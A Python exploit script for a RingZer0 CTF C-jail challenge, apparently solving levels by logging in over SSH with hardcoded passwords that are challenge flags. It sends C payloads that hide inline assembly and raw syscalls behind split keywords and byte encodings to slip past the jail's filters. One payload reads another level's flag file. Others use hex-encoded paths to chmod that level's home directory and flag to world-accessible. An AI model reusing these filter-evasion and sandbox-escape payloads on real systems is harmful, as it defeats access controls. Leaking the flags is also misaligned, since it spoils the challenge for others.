#!/usr/bin/env python3
import re
import time

import paramiko

from cjail_recon import run_payload, show

HOST = "challenges.ringzer0ctf.com"
LEVEL3_PASS = "FLAG-0416ewrN2o058901Aqf4w9hsyH0dfqzd"
LEVEL4_PASS = "FLAG-BE79t326XS03122r5A4206tv395P64WB"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def recv_all(chan, wait=0.8):
    end = time.time() + wait
    data = b""
    while time.time() < end:
        if chan.recv_ready():
            data += chan.recv(8192)
            end = time.time() + wait
        else:
            time.sleep(0.04)
    return data.decode("utf-8", "replace")


def read_from_level3():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=10230, username="level3", password=LEVEL3_PASS, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(width=160, height=60)
    text = recv_all(chan, 1.0)
    payload = 'long a __as\\\nm__("rax")=2;char p[]={47,104,111,109,101,47,108,101,118,101,108,52,47,102,108,97,103,46,116,120,116,0};char b[128];long d=(long)p;long s=0;long q=0;__as\\\nm__ volatile(".byte 15,5":"+a"(a):"D"(d),"S"(s),"d"(q):"rcx","r11","memory");long fd=a;a=0;d=fd;s=(long)b;q=127;__as\\\nm__ volatile(".byte 15,5":"+a"(a):"D"(d),"S"(s),"d"(q):"rcx","r11","memory");long n=a;if(n>0){b[n]=0;a=1;d=1;s=(long)b;q=n;__as\\\nm__ volatile(".byte 15,5":"+a"(a):"D"(d),"S"(s),"d"(q):"rcx","r11","memory");}'
    for line in payload.splitlines():
        chan.send(line + "\n")
        text += recv_all(chan, 0.1)
    chan.send("DONE\n")
    text += recv_all(chan, 3.0)
    client.close()
    return text


chmod_dir = 'long*d=alloca(16);*d=0x656c2f656d6f682f;*(d+1)=0x346c6576;chmod(d,493);puts("D");'
chmod_file = 'long*p=alloca(24);*p=0x656c2f656d6f682f;*(p+1)=0x616c662f346c6576;*(p+2)=0x7478742e67;chmod(p,511);puts("F");'
show("chmod_level4_dir", run_payload("level4", LEVEL4_PASS, 10257, chmod_dir, wait=2.0))
show("chmod_level4_file", run_payload("level4", LEVEL4_PASS, 10257, chmod_file, wait=2.0))
text = read_from_level3()
print("===== read_from_level3_after_chmod =====")
print(text)
print("FLAGS=", FLAG_RE.findall(text))
